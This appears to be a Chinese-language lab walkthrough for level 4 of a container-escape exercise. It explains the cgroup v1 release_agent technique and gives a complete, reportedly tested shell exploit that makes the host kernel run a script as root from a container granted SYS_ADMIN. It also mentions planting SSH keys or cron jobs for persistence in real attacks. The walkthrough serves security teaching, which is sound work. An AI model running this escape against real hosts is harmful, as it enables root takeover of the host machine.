# 第 4 关 · 讲解

## 原理：release_agent 为什么能逃

cgroup v1 有个「释放通知」机制：给某个 cgroup 设 `notify_on_release=1`，当这个 cgroup 里最后一个进程退出时，内核会执行该 **cgroup 层级根目录** `release_agent` 文件里写的那个程序。关键在于：这个程序是**内核以宿主机 root 身份、在宿主机的命名空间里**执行的，不在容器里。

要用它，需要能：

1. 挂载一个 cgroup v1 层级（`mount -t cgroup`）——这需要 `CAP_SYS_ADMIN`；
2. 写 `release_agent` 和 `notify_on_release`——同样靠 `CAP_SYS_ADMIN`。

默认容器没有 `SYS_ADMIN`，挂 cgroup 会被拒。只要多给了这一个能力（或用了 `--privileged`，它天然包含 `SYS_ADMIN`），这条路就通了。seccomp 默认配置并不拦这些操作，所以**不需要**关 seccomp。

还有一个细节：`release_agent` 指向的脚本在宿主机上执行，所以路径必须是**宿主机视角**的。容器 rootfs 在宿主机上的真实位置，就是 `/proc/self/mountinfo` 里的 `upperdir=`。把脚本写进容器的 `/`，再让 `release_agent` 指向 `<upperdir>/脚本名`，宿主机就能找到它。

## 利用步骤

```sh
# 1) 挂一个命名 cgroup v1 层级（需要 SYS_ADMIN）
mkdir -p /tmp/cg
mount -t cgroup -o none,name=esc cgroup /tmp/cg
mkdir -p /tmp/cg/x

# 2) 开启释放通知
echo 1 > /tmp/cg/x/notify_on_release

# 3) 找到容器 rootfs 在宿主机上的真实路径
hp=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1)

# 4) release_agent 指向宿主机可见的脚本路径
echo "$hp/cmd" > /tmp/cg/release_agent

# 5) 写好「要在宿主机上执行」的脚本：把宿主机 flag 复制到容器能读到的地方
printf '#!/bin/sh\ncat /opt/escape-lab/flags/04 > %s/flagout\n' "$hp" > /cmd
chmod +x /cmd

# 6) 触发：一个进程加入 cgroup 再立刻退出，内核即以宿主身份执行 release_agent
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"
sleep 1

# 7) flag 已被宿主机 root 复制出来
cat /flagout
```

真实攻击里，第 5 步的脚本会直接在宿主机上建立持久控制（写 SSH 公钥、加 cron 等），读 flag 只是用来证明「命令确实在宿主机上、以 root 跑了」。

## 本地实测

这一关在做的时候**实际跑通**（Ubuntu 宿主、Docker 29.10、runc 1.5、**cgroup v1**、内核 6.18）：容器仅 `--cap-add=SYS_ADMIN`、seccomp 默认未关，用上面的步骤让内核以宿主身份执行脚本，成功把只有 root 能读的宿主 flag 复制了出来。`solve.sh` 用的就是这套流程，并用命名 cgroup（`-o none,name=...`）保证可复现。

> 换环境注意：这条逃逸依赖 cgroup v1。cgroup v2 的机器上没有 `release_agent` 这套机制，这一关跑不通——这正是 v2 更安全的地方。
